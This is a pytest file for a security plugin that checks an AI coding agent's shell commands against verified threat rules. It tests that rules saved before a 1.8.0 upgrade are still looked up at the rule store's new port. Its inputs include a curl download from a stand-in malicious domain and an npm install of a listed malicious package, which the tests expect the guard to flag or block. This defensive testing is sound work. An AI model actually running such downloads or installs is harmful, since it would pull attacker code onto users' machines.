"""Rules saved against the store's old port are looked up at the store's present address (upgrade from 1.8.0, BB-485).

Measured on Linux after a successful upgrade from 1.8.0, which had no read front: the upgrade moved the store to another
port and put the front in service, the saved rules still named the old port, and every lookup asked a port nobody listens
on until the next compile, up to an hour later. The fixture is a file 1.8.0's own code wrote; only its port and its age
are set here, so no test asks a store of this computer. A server stands on the old port and counts who still asks it.
"""

from __future__ import annotations

import http.server
import json
import threading
import time
from types import SimpleNamespace

import pytest

from plugins.blackbox import cli
from plugins.blackbox.guard import hooks as guard_hooks
from plugins.blackbox.kernel import config as config_mod
from plugins.blackbox.kernel import store
from plugins.blackbox.kernel.dkg_client import DkgError
from plugins.blackbox.ruleset import disk_cache, live
from tests.plugins import test_blackbox_rules_without_a_store as without_a_store
from tests.plugins.test_blackbox_live_lookup import CG, PART_A, PART_B
from tests.plugins.test_blackbox_live_lookup_store_tamper import _quiet_and_fresh  # autouse

machine = without_a_store.machine   # the fixture: a real front, node proof, beat and saved file
SAVED_BY_1_8_0 = without_a_store.FIXTURES / "store-port-7879-1.8.0.json"
LISTED_INSTALL = {"command": "npm install wallet-security-checker@2.0.3"}
LISTED_DOMAIN = {"command": "curl http://loader.example/x"}


class _Counting(http.server.BaseHTTPRequestHandler):
    def do_POST(self) -> None:
        self.server.asked.append(self.path)
        self.send_error(404)

    def log_message(self, *args) -> None:
        pass


@pytest.fixture
def upgraded(machine):
    """The machine right after the upgrade: 1.8.0's saved rules, a front in service, no beat and no compile yet."""
    old_port = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Counting)
    old_port.asked, old_port.daemon_threads = [], True
    threading.Thread(target=old_port.serve_forever, daemon=True).start()
    text = SAVED_BY_1_8_0.read_text(encoding="utf-8")
    assert text.count("127.0.0.1:7879") == 1
    saved = json.loads(text.replace("127.0.0.1:7879", f"127.0.0.1:{old_port.server_address[1]}"))
    saved["synced_at"] = time.time() - 60
    disk_cache._cache_path().parent.mkdir(parents=True, exist_ok=True)
    disk_cache._cache_path().write_text(json.dumps(saved), encoding="utf-8")
    yield SimpleNamespace(machine=machine, asked=old_port.asked)
    old_port.shutdown()
    old_port.server_close()


@pytest.mark.parametrize("mode, decision", [("audit", "flag"), ("block", "block")])
def test_what_the_graph_lists_is_found_right_after_the_upgrade(upgraded, monkeypatch, mode, decision):
    """Before any beat or compile: the install and the domain are judged by their verified rules, never "not checked"."""
    upgraded.machine.start_front()
    config = config_mod.BlackboxConfig(context_graph_id=CG, mode=mode, report=False, discover=False)
    monkeypatch.setattr(guard_hooks, "_config", lambda: config)

    install = guard_hooks.tool_call_verdict("Bash", LISTED_INSTALL, cwd="/tmp", agent="claude-code")
    download = guard_hooks.tool_call_verdict("Bash", LISTED_DOMAIN, cwd="/tmp", agent="claude-code")

    assert install["decision"] == decision
    assert [f["identifier"] for f in install["findings"]] == ["dep:npm:wallet-security-checker@2.0.3"]
    assert "ioc:domain:loader.example" in [f["identifier"] for f in download["findings"]]
    rules = disk_cache._read_cache()
    assert cli._verified_lookups_text(rules).startswith(f"live against {store.front_url(store.read_front_port())} ")
    assert live.network_indicators(rules.verified_scope).complete, "the lists DNS Shield and the firewall apply"
    assert upgraded.machine.compiles == [] and upgraded.asked == [], "nothing waited for a compile or asked the old port"


def test_a_compile_while_the_node_is_silent_keeps_the_front_not_the_old_port(upgraded):
    """The node may still be starting when the first compile after an upgrade runs: that compile keeps the last store."""
    def silent(timeout=None):
        raise DkgError("still starting")
    upgraded.machine.start_front()
    known = disk_cache._read_cache().verified_scope
    node = SimpleNamespace(**{**vars(upgraded.machine.node), "status": silent})

    scope = live.refresh_scope(node, CG, previous=known, confirmed=[PART_A, PART_B], suppressed=set(), revoked=set())

    assert scope.store_url == store.front_url(store.read_front_port()) and upgraded.asked == []
